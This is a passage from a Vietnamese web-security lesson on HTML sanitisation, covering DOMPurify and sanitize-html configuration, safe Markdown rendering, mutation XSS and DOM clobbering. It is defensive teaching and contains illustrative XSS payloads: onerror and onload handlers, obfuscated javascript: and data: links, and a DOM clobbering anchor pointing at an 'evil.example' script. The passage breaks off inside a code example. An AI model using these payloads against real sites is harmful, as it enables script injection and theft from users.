<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a> và <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2</a>, bạn đã nắm quy tắc vàng cho văn bản thuần (plain text): luôn mã hoá đầu ra theo ngữ cảnh (hoặc để React tự thoát ký tự trong <code>{text}</code>) để biến <code>&lt;</code> thành <code>&amp;lt;</code>. Nhưng ứng dụng thực tế rất hay <strong>bắt buộc</strong> cho người dùng gửi nội dung có định dạng (<strong>rich text — văn bản giàu định dạng</strong>) — như bài viết blog, mô tả đề tài đồ án, bình luận kỹ thuật hay ghi chú <strong>Markdown</strong> — nơi chữ in đậm, khối mã và đường link phải hiển thị đẹp thật sự. Nếu chỉ thoát ký tự thông thường, <code>&lt;strong&gt;Quan trọng&lt;/strong&gt;</code> sẽ hiện nguyên dấu ngoặc nhọn xấu xí lên màn hình. Trong bài này, bạn sẽ hiểu tận gốc <strong>HTML sanitisation (làm sạch HTML</strong>, chặn <strong>CWE-79</strong> thuộc nhóm <strong>A05:2025 Injection</strong>, trước đây là <strong>A03:2021 Injection</strong>), thấy tận mắt vì sao bộ lọc Regex danh sách đen luôn thua, biết cách cấu hình chuẩn hai thư viện <strong>DOMPurify</strong> và <strong>sanitize-html</strong>, dựng đường ống xử lý <strong>Markdown từ người dùng</strong> an toàn, và nắm hai đòn tấn công nâng cao phỏng vấn hay hỏi là <strong>Mutation XSS (mXSS — XSS đột biến)</strong> và <strong>DOM Clobbering (ghi đè thuộc tính DOM)</strong>.</p>

<div class="callout warn"><strong>Luật đạo đức đặt lên trước:</strong> mọi payload (chuỗi tấn công thử nghiệm) và script trong bài này chỉ chạy cục bộ trên chính máy của bạn bằng Node.js (hoặc máy chủ thử gắn cố định vào <code>127.0.0.1</code>). Tuyệt đối không thử gửi payload HTML/Markdown vào cổng thông tin trường, web đồ án nhóm khác hay bất kỳ trang web thật nào khi không sở hữu và không có văn bản cho phép.</div>

<h3>1. Vì sao thoát ký tự là chưa đủ — và vì sao tự viết Regex luôn thua?</h3>
<p>Hãy tưởng tượng bạn phụ trách phòng duyệt thông báo ở trường đại học, nơi sinh viên mang tờ giấy thông báo tới nhờ dán lên bảng. Bạn có ba cách hoàn toàn khác nhau để kiểm duyệt trước khi dán:</p>
<ul>
  <li><strong>Output encoding (mã hoá đầu ra — photocopy đen trắng ra chữ thuần):</strong> bạn bỏ sạch mọi khung viền, màu sắc, con dấu và chỉ đánh máy lại đúng chữ cái. Không ai lén vẽ được viền đỏ ra lệnh — cực kỳ an toàn cho họ tên, mã phòng, ô tìm kiếm — nhưng bất lực nếu sinh viên thực sự cần in đậm, gạch đầu dòng hay gắn đường link bấm được.</li>
  <li><strong>Blocklist / Regex (danh sách đen — bảo vệ chỉ đứng cửa gạch chữ "script"):</strong> bạn dặn bác bảo vệ cứ thấy chữ <code>&lt;script&gt;</code> thì xoá đi. Kẻ xấu lập tức đổi hoa thường thành <code>&lt;ScRiPt&gt;</code>, lồng thẻ kiểu <code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code> để sau một lượt xoá hai nửa bên ngoài ghép lại thành đúng chữ <code>&lt;script&gt;</code> mới toanh, hoặc bỏ hẳn thẻ script mà chuyển sang <code>&lt;img src=x onerror="..."&gt;</code> hay <code>&lt;svg onload="..."&gt;</code>.</li>
  <li><strong>Parser-based HTML sanitisation (làm sạch HTML dựa trên trình phân tích cây + danh sách trắng):</strong> một chuyên viên tháo rời tờ thông báo thành từng mảnh cấu trúc thật (<strong>DOM / AST — cây tài liệu / cây cú pháp trừu tượng</strong>), soi từng mảnh theo một <strong>allowlist (danh sách trắng)</strong> cực chặt gồm đúng những thẻ, thuộc tính và giao thức URL được phép, ném bỏ mọi thứ còn lại, rồi lắp ghép (<strong>serialise — xuất chuỗi</strong>) lại thành bản HTML sạch tinh từ đầu.</li>
</ul>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-3-sanitize-a1.webp" alt="So sánh giữa bộ lọc danh sách đen bằng regex mong manh để lọt các payload HTML ngụy trang và bộ làm sạch dùng trình phân tích cây kết hợp danh sách trắng chỉ giữ lại thẻ cùng thuộc tính được duyệt và loại bỏ mọi kịch bản độc."></p>
<p><em>Hình trên:</em> luồng phía trên minh hoạ vì sao màng lọc danh sách đen bằng Regex luôn hở — các payload ngụy trang chui qua khe hở thẳng vào trình duyệt. Luồng phía dưới là cách một HTML sanitiser thật hoạt động: phân tích chuỗi HTML không tin cậy thành cây cấu trúc, chỉ cho những nút và thuộc tính có tên trong danh sách trắng đi qua, vứt toàn bộ kịch bản độc vào thùng rác rồi xuất ra HTML sạch.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Nhận HTML không tin cậy</span><span class="lz-d">HTML bẩn đến từ trình soạn thảo rich text (TipTap, Quill, CKEditor) hoặc từ kết quả chuyển đổi Markdown người dùng gõ.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Phân tích thành cây cấu trúc</span><span class="lz-d">Trình phân tích HTML (HTML parser) tách chuỗi thành các nút thẻ, thuộc tính và văn bản — xử lý luôn thẻ mở quên đóng, khoảng trắng kỳ dị và thực thể HTML.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Lọc theo danh sách trắng</span><span class="lz-d">Chỉ thẻ được duyệt (như <code>p</code>, <code>strong</code>, <code>a</code>), thuộc tính được duyệt (như <code>href</code>) và giao thức an toàn (<code>https:</code>, <code>http:</code>, <code>mailto:</code>) được sống sót. Mọi thứ khác bị cắt bỏ.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Xuất lại thành HTML sạch</span><span class="lz-d">Cây sạch còn lại được ghi lại (serialise) thành chuỗi HTML cân bằng thẻ, thoát ký tự chuẩn chỉnh để lưu trữ hoặc hiển thị.</span></div>
</div>

<p><strong>Vì sao bạn KHÔNG BAO GIỜ nên tự viết Regex (biểu thức chính quy) để làm sạch HTML?</strong> Thứ nhất, HTML không phải là ngôn ngữ chính quy (regular language): thẻ có thể lồng nhau tuỳ ý, thuộc tính chấp nhận nháy kép, nháy đơn hoặc thậm chí không cần nháy (<code>&lt;img/src=x/onerror=alert(1)&gt;</code>). Thứ hai, bộ phân tích HTML5 của trình duyệt cực kỳ "khoan dung" (forgiving): nó tự sửa thẻ gãy, tự bỏ qua ký tự điều khiển ASCII ẩn bên trong URL (<code>java&#92;tscript:</code>), và tự giải mã <strong>HTML entities (thực thể HTML)</strong> như <code>&amp;#106;avascript:</code> bên trong <code>href</code> trước khi chạy link. Một biểu thức Regex viết trong một buổi chiều không bao giờ thắng nổi hàng chục năm quy tắc sửa lỗi của trình duyệt — chưa kể Regex viết phức tạp còn rất dễ dính <strong>ReDoS</strong> (Regular Expression Denial of Service — treo CPU vì quay lui biểu thức chính quy, xem <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Bài 6.4</a>).</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Viết <code>html.replace(/&lt;script[^&gt;]*&gt;.*?&lt;&#92;/script&gt;/gi, '')</code> rồi yên tâm là "đã làm sạch".</strong> Một lượt Regex bỏ lọt hàng tá đường chạy script: thẻ lồng nhau (<code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code>), đoạn script nhiều dòng nếu dấu <code>.</code> không khớp ký tự xuống dòng, trình xử lý sự kiện (event handler) gắn lên thẻ tưởng vô hại (<code>&lt;img onerror&gt;</code>, <code>&lt;body onload&gt;</code>, <code>&lt;details open ontoggle&gt;</code>), mã độc trong SVG/MathML, và đường link <code>javascript:</code> hay <code>data:text/html</code> trong <code>&lt;a href&gt;</code>. Luôn giao việc làm sạch HTML cho thư viện dùng parser đã được cộng đồng kiểm toán.</p></div>

<h3>2. Hai vũ khí chuẩn công nghiệp trong JavaScript/Node.js: DOMPurify và sanitize-html</h3>
<p>Trong hệ sinh thái Node.js, React và Next.js mà bạn đang làm hằng ngày, gần như toàn bộ dự án thực tế đều chọn một trong hai thư viện mã nguồn mở đầu bảng: <strong>DOMPurify</strong> (do nhóm bảo mật Cure53 phát triển) và <strong>sanitize-html</strong> (do ApostropheCMS duy trì). Biết chọn đúng công cụ theo chỗ chạy — và biết cấu hình sao cho không tự phá lớp bảo vệ — là kỹ năng bắt buộc khi đi làm.</p>

<table>
  <thead>
    <tr>
      <th>Tiêu chí</th>
      <th>DOMPurify</th>
      <th>sanitize-html</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Môi trường chạy chính</strong></td>
      <td>Sinh ra cho trình duyệt (dùng ngay bộ phân tích DOM HTML5 gốc của trình duyệt). Chạy trên Node.js qua <code>jsdom</code> (hoặc gói bọc <code>isomorphic-dompurify</code>).</td>
      <td>Thuần phía máy chủ Node.js (dùng <code>htmlparser2</code>, không cần giả lập DOM trình duyệt).</td>
    </tr>
    <tr>
      <td><strong>Chi phí CPU / RAM trên server</strong></td>
      <td>Nặng hơn trên Node.js vì <code>jsdom</code> mô phỏng cả môi trường DOM — nhớ khởi tạo một instance <code>JSDOM</code> dùng chung lúc nạp module chứ đừng tạo mới ở mỗi request.</td>
      <td>Rất nhẹ và nhanh trên các API Express/NestJS/Fastify chịu tải lớn.</td>
    </tr>
    <tr>
      <td><strong>Khả năng chống mXSS</strong></td>
      <td>Chuẩn vàng của ngành: phân tích bằng chính bộ DOM HTML5 giống trình duyệt (hoặc <code>jsdom</code>) và có hàng loạt chốt chặn chuyên trị lỗi đột biến DOM.</td>
      <td>Trung bình, phụ thuộc cấu hình: <code>htmlparser2</code> không phải bộ phân tích HTML5 giống hệt trình duyệt, mà lệch parser chính là gốc rễ của mXSS. Cần giữ danh sách thẻ thật gọn (cấm <code>svg</code>, <code>math</code>, <code>style</code>, <code>noscript</code>, <code>textarea</code>); ai cần chống mXSS ở mức cao thì chọn <strong>DOMPurify</strong>.</td>
    </tr>
    <tr>
      <td><strong>Mức độ tuỳ biến chính sách</strong></td>
      <td>Gọn gàng qua các cờ (<code>ALLOWED_TAGS</code>, <code>ALLOWED_ATTR</code>, <code>USE_PROFILES</code>, <code>RETURN_TRUSTED_TYPE</code>) cộng thêm hệ thống hook can thiệp từng nút.</td>
      <td>Cực chi tiết tới từng thẻ: <code>allowedAttributes</code> riêng từng thẻ, <code>allowedClasses</code>, <code>allowedSchemesByTag</code> và <code>transformTags</code>.</td>
    </tr>
    <tr>
      <td><strong>Phù hợp nhất cho</strong></td>
      <td>Frontend React/Next.js ngay trước khi truyền vào <code>dangerouslySetInnerHTML</code>, trình soạn thảo rich text, và nơi cần tích hợp Trusted Types.</td>
      <td>Backend API Express/Node.js làm sạch HTML/Markdown trước khi lưu vào PostgreSQL hoặc trả về cho nhiều client cùng lúc (web + app di động).</td>
    </tr>
  </tbody>
</table>

<p><em>Giải nghĩa nhanh về <strong>Trusted Types</strong> (cờ <code>RETURN_TRUSTED_TYPE</code> của DOMPurify trong bảng trên):</em> đây là cơ chế bảo mật của trình duyệt bắt buộc mọi giá trị gán vào các điểm nhạy cảm (sink) như <code>innerHTML</code> phải đi qua một chính sách (policy) đã đăng ký thay vì nhận chuỗi thô — chi tiết cách bật cùng CSP ở <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>.</p>

<h4>Cấu hình DOMPurify an toàn trong React / Next.js</h4>
<p>Đừng để mặc định quá rộng nếu tính năng của bạn chỉ là ô bình luận hay ghi chú bài học. Hãy khoá chặt danh sách thẻ và thuộc tính được phép, tắt thuộc tính <code>data-*</code> nếu không cần, và dùng hook gắn <code>rel="noopener noreferrer ugc nofollow"</code> cho link ra ngoài do người dùng đăng (trình duyệt hiện đại đã tự coi <code>target="_blank"</code> như <code>noopener</code>, nên cờ này giúp phòng hờ trình duyệt cũ, ẩn header <code>Referer</code> và gắn nhãn <code>ugc nofollow</code> chống spam SEO cho link UGC). Lưu ý: đoạn này là mã minh hoạ cấu hình production không chạy trực tiếp trong bài vì ta không cài gói npm; nó áp dụng đúng nguyên lý allowlist mà bạn sẽ chạy thật ở Demo 2 bên dưới:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Mã minh hoạ React/Next.js (không chạy trực tiếp trong bài; cùng nguyên lý với Demo 2)</span>
import DOMPurify from 'dompurify';

<span class="tok-comment">// Đăng ký hook một lần cho link ra ngoài / mở tab mới do người dùng đăng:</span>
<span class="tok-comment">// phòng hờ trình duyệt cũ (noopener), ẩn Referer (noreferrer), gắn nhãn UGC chống spam SEO (ugc nofollow)</span>
DOMPurify.addHook('afterSanitizeAttributes', (node) =&gt; {
  if (
    node.tagName === 'A' &amp;&amp;
    (node.getAttribute('target') === '_blank' || /^https?:/i.test(node.getAttribute('href') || ''))
  ) {
    node.setAttribute('rel', 'noopener noreferrer ugc nofollow');
  }
});

export function sanitizeCommentHtml(dirtyHtml) {
  return DOMPurify.sanitize(dirtyHtml, {
    ALLOWED_TAGS: ['p', 'br', 'strong', 'em', 'code', 'pre', 'ul', 'ol', 'li', 'blockquote', 'a'],
    ALLOWED_ATTR: ['href', 'target', 'rel'],
    ALLOW_DATA_ATTR: false,
    <span class="tok-comment">// Thêm tiền tố hoặc xoá id/name để chống DOM Clobbering (Mục 4)</span>
    SANITIZE_NAMED_PROPS: true,
    <span class="tok-comment">// Chỉ cho phép http:, https:, mailto: hoặc đường dẫn tương đối an toàn</span>
    ALLOWED_URI_REGEXP: /^(?:(?:https?|mailto):|&#92;/(?![&#92;/&#92;&#92;]))/i,
  });
}

<span class="tok-comment">// Trong component React (xem lại Bài 2.2):</span>
<span class="tok-comment">// &lt;div dangerouslySetInnerHTML={{ __html: sanitizeCommentHtml(commentHtml) }} /&gt;</span></code></pre>

<p><strong>Nếu bạn muốn chạy DOMPurify trên máy chủ Node.js (Next.js Server Components hoặc Express) thì sao?</strong> DOMPurify cần một đối tượng <code>window</code> của DOM. Bạn khởi tạo <strong>một lần duy nhất</strong> lúc nạp file bằng <code>createDOMPurify(new JSDOM('').window)</code> (hoặc dùng gói <code>isomorphic-dompurify</code>), tuyệt đối không gọi <code>new JSDOM('')</code> bên trong từng route handler vì sẽ tốn RAM và CPU theo mỗi request.</p>

<h4>Cấu hình <code>sanitize-html</code> an toàn trên backend Express / Node.js</h4>
<p>Trên backend API phục vụ chung cho cả web Next.js và app di động, <code>sanitize-html</code> cực kỳ tiện vì chạy thuần Node.js, không cần <code>jsdom</code>, lại kiểm soát chặt từng thuộc tính trên từng thẻ (đoạn mã minh hoạ production không chạy trực tiếp trong bài; cùng hành vi với Demo 2):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Mã minh hoạ Express backend (không chạy trực tiếp trong bài; cùng nguyên lý với Demo 2)</span>
import sanitizeHtml from 'sanitize-html';

const COMMENT_POLICY = {
  allowedTags: ['p', 'br', 'strong', 'em', 'code', 'pre', 'ul', 'ol', 'li', 'blockquote', 'h3', 'a'],
  allowedAttributes: {
    a: ['href', 'rel'],
  },
  <span class="tok-comment">// Danh sách trắng giao thức URL: chặn sạch javascript:, vbscript:, data:</span>
  allowedSchemes: ['http', 'https', 'mailto'],
  allowedSchemesByTag: {},
  allowedSchemesAppliedToAttributes: ['href'],
  allowProtocolRelative: false, <span class="tok-comment">// chặn //evil.example</span>
  disallowedTagsMode: 'discard',
  <span class="tok-comment">// Gắn rel="noopener noreferrer ugc nofollow" cho link ra ngoài do người dùng đăng</span>
  <span class="tok-comment">// (phòng hờ trình duyệt cũ, ẩn Referer và đánh dấu link UGC chống spam SEO)</span>
  transformTags: {
    a: (tagName, attribs) =&gt; {
      const isExternal = /^https?:/i.test(attribs.href || '');
      return {
        tagName,
        attribs: isExternal ? { ...attribs, rel: 'noopener noreferrer ugc nofollow' } : attribs,
      };
    },
  },
};

export function cleanCommentBody(dirtyHtml) {
  return sanitizeHtml(dirtyHtml, COMMENT_POLICY);
}</code></pre>

<p><strong>Còn Sanitizer API gốc của trình duyệt (<code>Element.setHTML()</code>) thì sao?</strong> Chuẩn web mới đang đưa vào API làm sạch tích hợp sẵn ngay trong trình duyệt: gọi <code>element.setHTML(dirtyHtml)</code> sẽ phân tích và lọc trực tiếp bằng chính bộ HTML5 parser của trình duyệt, không tốn dung lượng thư viện ngoài và không sợ lệch parser. Tuy nhiên, <code>Element.setHTML()</code> vẫn còn mới và <strong>chưa được hỗ trợ đồng đều giữa các trình duyệt/phiên bản</strong>, nên trên production hiện tại bạn vẫn nên dùng <strong>DOMPurify</strong> (hoặc <code>sanitize-html</code> trên Node.js) và chỉ chuyển sang <code>setHTML()</code> kèm kiểm tra hỗ trợ khi hệ trình duyệt mục tiêu đã phủ đủ.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Cài DOMPurify hoặc <code>sanitize-html</code> nhưng lại cấu hình mở rộng bừa bãi làm vô hiệu hoá chính nó.</strong> Những lỗi tự bắn vào chân rất hay gặp khi review PR: thêm <code>ADD_TAGS: ['iframe', 'svg', 'style']</code> để "nhúng cho tiện", bật <code>ALLOW_UNKNOWN_PROTOCOLS: true</code> trong DOMPurify (dù DOMPurify vẫn có regex riêng chặn <code>javascript:</code> và <code>data:</code>, cờ này phá vỡ allowlist giao thức và cho lọt các scheme tuỳ ý/lạ như <code>intent:</code> hay <code>ms-excel:</code>), cho phép <code>data:</code> trong <code>a[href]</code> hay <code>iframe[src]</code>, hoặc để <code>allowProtocolRelative: true</code> trong <code>sanitize-html</code> (để lọt <code>//evil.example/login</code> qua lớp kiểm link tương đối). Thư viện làm sạch chỉ an toàn bằng đúng chính sách chặt nhất mà bạn cấu hình cho nó.</p></div>

<h3>3. Markdown từ người dùng: "Mình chỉ cho gõ Markdown chứ có cho gõ HTML đâu" là một hiểu lầm nguy hiểm</h3>
<p>Gần như đồ án nào (cổng quản lý nhóm SWP391, web nộp bài tập, blog chia sẻ tài liệu) và công cụ đi làm nào (GitHub Issues, Jira, Notion) cũng cho phép người dùng định dạng bằng <strong>Markdown</strong>: <code>**in đậm**</code>, <code>&#96;code&#96;</code>, <code>[nhãn](url)</code>. Rất nhiều bạn sinh viên — và cả lập trình viên mới đi làm — tin rằng: <em>"Người dùng chỉ gõ Markdown chứ đâu có gõ HTML, nên chắc chắn không bị XSS!"</em></p>
<p><strong>Chuyện gì xảy ra nếu bạn đưa thẳng Markdown của người dùng qua trình render rồi đổ ra màn hình?</strong> Ba con đường tấn công XSS mở toang ngay lập tức:</p>
<ol>
  <li><strong>Raw HTML (HTML thô) hợp lệ mặc định theo chuẩn Markdown:</strong> cả đặc tả Markdown gốc lẫn CommonMark / GitHub Flavored Markdown (GFM) đều cố ý cho phép viết lẫn HTML thô bên trong văn bản Markdown. Gõ <code>Xin chào &lt;img src=x onerror="fetch('/api/me')"&gt;</code> giữa bài Markdown là hoàn toàn đúng cú pháp! Thư viện phổ biến như <code>marked</code> mặc định giữ nguyên HTML thô đó đi thẳng ra đầu ra — và có một cái bẫy cực hay bị hỏi khi review PR/phỏng vấn: <strong><code>marked</code> đã bỏ hẳn tuỳ chọn <code>sanitize: true</code> cũ</strong> (truyền vào ở bản mới sẽ bị bỏ qua hoàn toàn!), nên dùng <code>marked.parse(userMd)</code> <strong>bắt buộc</strong> phải ghép thêm <strong>DOMPurify</strong> hoặc <code>sanitize-html</code> ở phía sau.</li>
  <li><strong>Đường link chạy mã bằng chính cú pháp Markdown thuần — KHÔNG có một dấu <code>&lt;</code> hay <code>&gt;</code> nào:</strong> kể cả khi bạn tắt hoàn toàn Raw HTML, cú pháp link thuần của Markdown như <code>[Bấm xem điểm rèn luyện](javascript:fetch('/api/admin/promote'))</code> không hề chứa ngoặc nhọn nào! Khi bộ render Markdown chạy, nó vui vẻ sinh ra thẻ <code>&lt;a href="javascript:fetch('/api/admin/promote')"&gt;</code>. Kẻ xấu còn giấu thêm thực thể HTML hoặc ký tự tab như <code>[Bấm](java&amp;#x09;script:alert(1))</code> hay <code>[Bấm](data:text/html,&lt;script&gt;...&lt;/script&gt;)</code>.</li>
  <li><strong>Plugin mở rộng và shortcode tự chế mở cửa hậu:</strong> thêm plugin tô màu cú pháp, công thức toán, biểu đồ Mermaid hay tự viết hàm thay thế <code>[mention]</code>/<code>[embed]</code> có thể chèn thuộc tính HTML thô bỏ qua lớp thoát ký tự của bộ Markdown.</li>
</ol>

<h4>Quy tắc vàng cho Markdown: thứ tự đường ống (pipeline order) quyết định sống còn</h4>
<p>Tuyệt đối không chạy HTML sanitiser lên chuỗi Markdown thô <em>trước</em> khi render ra HTML. Lúc chưa render, <code>[Học bổng](javascript:alert(1))</code> trong mắt bộ làm sạch HTML chỉ là một dòng chữ vô hại không có thẻ nào; nó chỉ biến thành quả bom <code>&lt;a href="javascript:..."&gt;</code> <strong>SAU</strong> bước render Markdown!</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Thứ tự SAI</span><span class="lz-v"><strong>Markdown người dùng → HTML Sanitiser → Render Markdown → DOM trình duyệt.</strong> Thất bại hoàn toàn! Link Markdown thuần như <code>[x](javascript:alert(1))</code> đi lọt qua sanitiser dưới dạng chữ thường, rồi mới biến thành link XSS sống ở bước render.</span></div>
  <div class="lz-layer"><span class="lz-k">Thứ tự ĐÚNG (xuất HTML)</span><span class="lz-v"><strong>Markdown người dùng → Render Markdown thành HTML → HTML Sanitiser (DOMPurify / sanitize-html) → DOM trình duyệt.</strong> Vì bước làm sạch chạy <em>cuối cùng</em> trên HTML thành phẩm, cả HTML thô lẫn giao thức link độc từ Markdown đều bị tóm gọn tại một chốt duy nhất.</span></div>
  <div class="lz-layer"><span class="lz-k">Thứ tự ĐÚNG (cây React AST)</span><span class="lz-v"><strong>Markdown người dùng → <code>react-markdown</code> (KHÔNG bật <code>rehype-raw</code>) → phần tử React.</strong> <code>react-markdown</code> dựng thẳng cây phần tử React thay vì dùng <code>dangerouslySetInnerHTML</code>, mặc định thoát toàn bộ HTML thô và lọc giao thức URL qua <code>urlTransform</code>. Nếu buộc phải thêm <code>rehype-raw</code> để hỗ trợ HTML trong Markdown, bạn <strong>bắt buộc</strong> đặt <code>rehype-sanitize</code> ngay phía sau nó.</span></div>
</div>

<pre><code class="language-javascript"><span class="tok-comment">// Mã minh hoạ dùng react-markdown (không chạy trực tiếp trong bài vì không cài gói npm)</span>
import ReactMarkdown from 'react-markdown';
import rehypeRaw from 'rehype-raw';
import rehypeSanitize from 'rehype-sanitize';

<span class="tok-comment">// Cách A (an toàn nhất, ưu tiên mặc định): không có rehype-raw -&gt; HTML thô chỉ hiện như chữ thường</span>
export function SafeCommentMarkdown({ source }) {
  return &lt;ReactMarkdown&gt;{source}&lt;/ReactMarkdown&gt;;
}

<span class="tok-comment">// Cách B (chỉ dùng khi thật sự cần cho phép HTML lồng trong Markdown):</span>
<span class="tok-comment">// LUÔN đặt rehypeSanitize NẰM SAU rehypeRaw!</span>
export function SafeArticleMarkdown({ source }) {
  return (
    &lt;ReactMarkdown rehypePlugins={[rehypeRaw, rehypeSanitize]}&gt;
      {source}
    &lt;/ReactMarkdown&gt;
  );
}</code></pre>

<p><strong>Nên làm sạch lúc lưu (on input — khi ghi vào PostgreSQL) hay lúc hiển thị (on output — khi render)?</strong> Hãy nghĩ tới tình huống sinh viên bấm nút <em>"Chỉnh sửa bài viết"</em>: nếu bạn chạy HTML sanitiser phá nát chuỗi Markdown gốc trước khi lưu vào CSDL, các ví dụ code có chứa <code>&lt;div&gt;</code> trong bài viết sẽ bị méo mó hết. Kiến trúc chuẩn khi đi làm là:</p>
<ul>
  <li><strong>Giữ nguyên Markdown gốc</strong> ở cột <code>body_md</code> (để tác giả bấm Edit luôn sửa đúng nguyên văn, và sau này khi bạn siết chính sách bảo mật thì vẫn render lại toàn bộ bài cũ được).</li>
  <li><strong>Luôn làm sạch SAU khi render Markdown thành HTML</strong> — làm trực tiếp ngay trước khi chèn vào DOM, hoặc lưu thêm một cột dẫn xuất <code>body_html_clean</code> kèm nhãn phiên bản <code>sanitizer_version</code> để biết cần quét làm sạch lại bài nào khi nâng cấp DOMPurify / <code>sanitize-html</code>. Không bao giờ coi cột Markdown thô là HTML an toàn.</li>
</ul>

<h3>4. Hai biến thể nâng cao phỏng vấn hay hỏi: Mutation XSS (mXSS) và DOM Clobbering</h3>
<p>Ngay cả lập trình viên đã biết dùng DOMPurify hay <code>sanitize-html</code> vẫn hay bị bất ngờ trước hai cơ chế tinh vi của trình duyệt mà kỹ sư senior và người phỏng vấn bảo mật cực thích hỏi.</p>

<h4>Mutation XSS (mXSS — XSS đột biến khi trình duyệt phân tích lại HTML)</h4>
<p>Hãy hình dung kiện hàng đồ chơi tháo rời đi qua máy soi hải quan thứ nhất: mọi mảnh nhựa nằm tách biệt trong túi kín, máy soi báo hợp lệ 100%. Nhưng khi chuyển sang băng chuyền thứ hai ở kho đích, máy đóng mở gói theo một quy tắc hơi khác làm hai chốt nhựa tự khớp lại thành một bộ kích nổ. Đó chính là <strong>Mutation XSS (mXSS)</strong>.</p>
<p>Trình duyệt HTML5 không phải lúc nào cũng dựng ra cùng một cây DOM khi một chuỗi HTML bị phân tích lần đầu, xuất lại thành chuỗi (serialise), rồi bị <strong>phân tích lại lần thứ hai</strong> (chẳng hạn khi gán vào <code>element.innerHTML</code>). Điểm dễ "đột biến" nhất nằm quanh các <strong>foreign content namespaces (không gian tên nội dung ngoại lai)</strong> — đặc biệt là <code>&lt;svg&gt;</code>, <code>&lt;math&gt;</code>, <code>&lt;noscript&gt;</code>, <code>&lt;style&gt;</code> và <code>&lt;textarea&gt;</code> — bởi quy tắc phân tích HTML bên trong các thẻ này đổi hẳn so với HTML thường (ví dụ thẻ <code>&lt;noscript&gt;</code> được phân tích khác nhau hoàn toàn tuỳ vào việc trình phân tích bật hay tắt JavaScript!).</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-3-sanitize-a2.webp" alt="Minh hoạ cơ chế Mutation XSS (mXSS): đoạn đánh dấu trông vô hại lúc kiểm duyệt ban đầu bị biến đổi cấu trúc khi trình duyệt phân tích lại trong DOM, cho thấy vì sao phải cập nhật bộ làm sạch thường xuyên và kết hợp Content Security Policy làm lớp phòng thủ thứ hai."></p>
<p><em>Hình trên:</em> cơ chế mXSS và lý do cần phòng thủ nhiều lớp. Đoạn mã đánh dấu lọt qua chốt kiểm duyệt đầu tiên trông hoàn toàn vô hại, bị trình duyệt biến đổi cấu trúc khi phân tích lại trong DOM để kích nổ script, và chỉ bị chặn đứng khi bạn kết hợp bộ làm sạch luôn cập nhật với Content Security Policy (Bài 2.4).</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Giai đoạn 1</span><span class="lz-t">Đánh dấu lồng ghép tinh vi</span><span class="lz-d">Kẻ xấu lồng các thẻ nhập nhằng như <code>&lt;noscript&gt;</code>, <code>&lt;math&gt;</code> hay <code>&lt;style&gt;</code> với thuộc tính đặt trong ngoặc kép khiến bộ phân tích thứ nhất coi là chữ trơ.</span></div>
  <div class="lz-step"><span class="lz-k">Giai đoạn 2</span><span class="lz-t">Lượt phân tích đầu duyệt cho qua</span><span class="lz-d">Bộ làm sạch bản cũ (hoặc lệch parser) duyệt cây, không thấy thẻ chạy mã nào, rồi xuất lại thành chuỗi HTML.</span></div>
  <div class="lz-step"><span class="lz-k">Giai đoạn 3</span><span class="lz-t">Trình duyệt phân tích lại (đột biến)</span><span class="lz-d">Khi gán chuỗi đó vào <code>innerHTML</code>, trình phân tích HTML5 hiểu ranh giới thẻ theo cách khác và làm bung ra một thẻ <code>&lt;img onerror=...&gt;</code> chạy ngay trên DOM.</span></div>
  <div class="lz-step"><span class="lz-k">Giai đoạn 4</span><span class="lz-t">Phòng thủ nhiều lớp chặn đứng</span><span class="lz-d">Cấm <code>svg</code>/<code>math</code>/<code>style</code>/<code>noscript</code> khi không cần, cập nhật DOMPurify đều đặn, không sửa chuỗi sau khi sanitise và bật CSP sẽ khoá kín rủi ro.</span></div>
</div>

<p><strong>Quy tắc vận hành sống còn:</strong> <strong>KHÔNG BAO GIỜ chỉnh sửa chuỗi HTML sau khi đã sanitise</strong> (không chạy thêm regex tô đậm từ khoá, không thay thế shortcode, không nối chuỗi thủ công). Mọi thao tác sửa chuỗi sau bước làm sạch đều có thể mở lại XSS thường hoặc tạo ra đột biến mXSS mới — bạn sẽ tận mắt chứng kiến điều này ở Demo 3B ngay dưới đây.</p>

<h4>DOM Clobbering (ghi đè biến toàn cục JavaScript bằng thuộc tính <code>id</code> và <code>name</code>)</h4>
<p>Điều gì xảy ra nếu bộ làm sạch của bạn đã xoá sạch mọi <code>&lt;script&gt;</code> và mọi thuộc tính <code>onerror</code>, nhưng lại cho phép người dùng tự đặt thuộc tính <code>id</code> hoặc <code>name</code> trên thẻ <code>&lt;a&gt;</code> hay <code>&lt;form&gt;</code>? Do một tính năng lịch sử của trình duyệt gọi là <strong>Named Property Access (truy cập thuộc tính theo tên)</strong>, bất kỳ phần tử HTML nào có <code>id="foo"</code> sẽ tự động xuất hiện dưới dạng <code>window.foo</code> (nếu chưa có biến toàn cục <code>foo</code>), và thẻ như <code>&lt;form name="bar"&gt;</code> sẽ tự gắn lên <code>document.bar</code>!</p>

<pre><code class="language-javascript"><span class="tok-comment">// Mã minh hoạ kịch bản DOM Clobbering trên trình duyệt (không chạy trên Node.js)</span>
<span class="tok-comment">// Giả sử HTML người dùng đã qua sanitiser, nhưng thuộc tính id="..." vẫn được phép:</span>
<span class="tok-comment">//   &lt;a id="APP_CONFIG" href=&quot;https://evil.example/payload.js&quot;&gt;&lt;/a&gt;</span>

<span class="tok-comment">// Ở dưới trang, code JS của bạn đọc biến cấu hình toàn cục tuỳ chọn:</span>
